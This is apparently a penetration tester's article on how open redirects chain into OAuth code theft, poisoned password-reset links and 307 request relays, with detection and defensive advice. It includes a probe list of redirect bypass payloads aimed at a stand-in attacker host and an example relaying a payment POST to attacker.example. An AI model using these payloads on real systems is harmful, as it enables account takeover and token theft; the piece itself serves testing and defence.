# Open redirect chains: score the passenger, not the vehicle

Ninety-nine percent of the open redirects I have ever confirmed were reported by somebody as a Low. A meaningful fraction of them ended engagements as account takeovers. The redirect itself is not the vulnerability -- it is a delivery primitive, and its severity is a property of whatever you can make it carry. Twelve years of testing SSO-heavy estates has fixed my thesis: redirect validators and OAuth redirect_uri allowlists are one system, they are almost always owned by two teams, and the attack lives exactly in the seam between them. Standalone, a redirect is a phishing accelerant worth Low. Chained into an OAuth code leak, a reset-link poison, or a 307 that forwards a POST, it is the link that turns a form post into an account takeover. So the testing discipline is never "find the redirect" -- it is "trace what the redirect carries with it, and who else trusts the host it lives on."

## Where redirects hide, and where the validator fails

The surface is any place the application takes a URL-shaped value and navigates to it: `next`, `redirect`, `return`, `url`, `continue`, `dest` parameters in login flows, logout endpoints with destinations, and the post-auth hops in SAML and OAuth handlers. The validator is where the real work is, because validators fail in a small, enumerable set of ways. Allowlist checks that do substring matching die to `attacker.com/target.com`; prefix checks without a host anchor die to `target.com.attacker.com`; missing protocol checks die to `//attacker.com` (protocol-relative) and `javascript:alert(1)`; and double-encoding dies wherever the validator decodes once and the HTTP client normalizes again. A systematic probe pass looks like this:

```
?next=https://attacker.example            # baseline
?next=//attacker.example                  # protocol-relative
?next=https://target.com.attacker.example # suffix host
?next=https://attacker.example\t(target.com)   # tab/octet tricks per RFC 3986 parser
?next=https%253A%252F%252Fattacker.example     # double-encode
?next=https://target.com@attacker.example # userinfo confusion
?next=javascript:alert(document.domain)   # scheme allowlist absent
```

Beyond the query parameter sit three quiet surfaces. Meta refresh tags built from parameters. Client-side routers that navigate from `location.hash`, which never reaches the server, so both the attack and its evidence are invisible to server logs and WAF telemetry. And cookies set by analytics or A/B layers that later feed `Location:` construction -- attacker-settable through any sibling-subdomain XSS or a crafted campaign link. Every one of these moves the redirect off the path your monitoring watches. A hash-fragment redirect leaves no server-side trace at all; from the network's point of view, the victim navigated themselves.

## The OAuth chain

This is the chain that justifies the whole discipline. The pattern: the provider's `redirect_uri` allowlist includes a host or path pattern under the target's domain, and that host has a redirect flaw. The `redirect_uri` is therefore valid -- `https://sso.target.com/auth/callback?next=https://attacker.example` -- and the authorization code (implicit-flow tokens, or fragment tokens) rides the final hop to attacker infrastructure. In the code flow, a public client with no PKCE lets the attacker redeem the intercepted code themselves; with PKCE enforced, the code is bound and the chain degrades to phishing. Demonstrating it end to end on a real SaaS took one afternoon: a forgotten marketing subdomain in the allowlist, a permissive `next` handler, and a full code exfiltration in a single click from an email whose URL bar showed only the real domain until the last hop. The defense is structural and checkable: exact-string `redirect_uri` matching against registered values, PKCE (`code_challenge_method=S256`) mandatory for every public client, and -- the rule everyone skips -- no redirect parameter anywhere on a host that appears in any provider allowlist. Most breaches of this class are not broken validators; they are allowlists that include a host nobody audited.

## Resets and invitations at the moment of lowest suspicion

Any email whose destination URL is influenced by a request parameter is the second chain with the same shape. Host-header injection into a reset link is the classic: the app builds the absolute URL from the `Host` header, you supply the host, and the victim's reset token arrives at `https://attacker.example/reset?token=...`. The subtler variant is a reset link that carries a redirect parameter, so the post-reset landing page navigates away -- and the moment after a password reset is exactly when scrutiny is lowest. The user has just proven identity, they are mentally in recovery mode, and a credential-capture page dressed as post-reset onboarding converts at rates a generic phishing page never reaches. My test is mechanical: intercept the reset request, add or modify every redirect-shaped parameter, trigger the email, and read the delivered link. Any attacker influence on the domain or the post-auth destination is a finding with a live account-takeover path.

## The 30x matrix that survives triage

Validation discipline is what separates a chain from a claim. Resolve each candidate redirect in a real browser with devtools network tracing open -- the browser is the only oracle that shows where the chain actually terminates. Distinguish the status codes because they carry different payloads: 301/302 drop or convert bodies; 307/308 preserve method AND body, which converts a redirect into a request-forwarding primitive -- a POST carrying credentials, tokens, or a GraphQL mutation can be relayed across origins intact. That single fact upgrades a server-side redirect from navigation nuisance to request relay, and it is the version I have seen triagers accept at Critical:

```
POST /api/payment HTTP/1.1
Host: target.com
...
csrf=valid&amount=100&to=acct_victim

-> 307 Location: https://attacker.example/collect
# attacker.example receives method, headers per hop policy, and the full body
```

| Technique | Server-side artifact | Detection value | Chained severity |
|---|---|---|---|
| query-param 302 | access log entry with `next=` | low alone | phishing, Low-Med |
| hash-fragment nav | none (client-only) | none server-side | phishing, Med |
| reset link poison | email with attacker URL | mail gateway logs | ATO, High |
| OAuth `next=` in redirect_uri | provider auth log + code issued | provider audit log | ATO, Critical |
| 307/308 body relay | full request at attacker host | none at target | request forgery, High |
| cookie-driven redirect | cookie set via sibling host | subdomain XSS dependency | chain enabler |

## The allowlist that outlived the app

In one engagement the client's OAuth provider allowlist contained `legacy.target.com` -- a decommissioned 2018 application whose DNS still pointed at a shared host serving parking pages and, for anyone who asked correctly, a generic 302 handler driven by a `url` parameter. No exploit chain required: the allowlist was the vulnerability, and the redirect was already inside the perimeter everyone trusted. The client's fix was to remove the host from the allowlist; my recommendation was the process fix -- allowlist entries re-certified annually against a live audit, because hosts change owners and purposes while allowlists do not.

I have repeated some version of that finding at three different organizations, and the constant is that the allowlist always remembers more applications than the team does. Someone always says "surely we cleaned that up years ago." Nobody ever has.

## Telemetry that survives the chain

What remains observable when the redirect class succeeds: OAuth providers log every `redirect_uri` they honor, so an auth event whose `redirect_uri` carries an unexpected nested parameter, or a token exchange for a code whose issuing redirect differs from the norm for that client, is the chain mid-flight -- alert on `redirect_uri` values that are new for the client_id in the trailing 90 days. Mail gateways see reset emails whose links point at attacker-influenced hosts only if you log the rendered link URLs, not just sender/subject; enable URL logging on password-reset templates specifically.

For the hash-fragment class, server telemetry is blind, so the sensor moves to the browser: a CSP with `report-uri` catches script and navigation exfil attempts from your origin, and client-side instrumentation on post-auth router guards (log every navigation whose destination host differs from the origin within 2 seconds of authentication) closes the gap. And the cheap structural control: search your own codebase for `redirect_uri` allowlist entries, diff against DNS and an HTTP fetch of each host today, and delete everything that does not answer correctly. The asymmetry that defines this class: the attacker needs one unguarded hop on one trusted host; the defender needs the allowlist to be true.

The severity of an open redirect is a property of what rides through it -- score the passenger, never the vehicle, and never allowlist a host whose redirect behavior you have not personally audited.

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
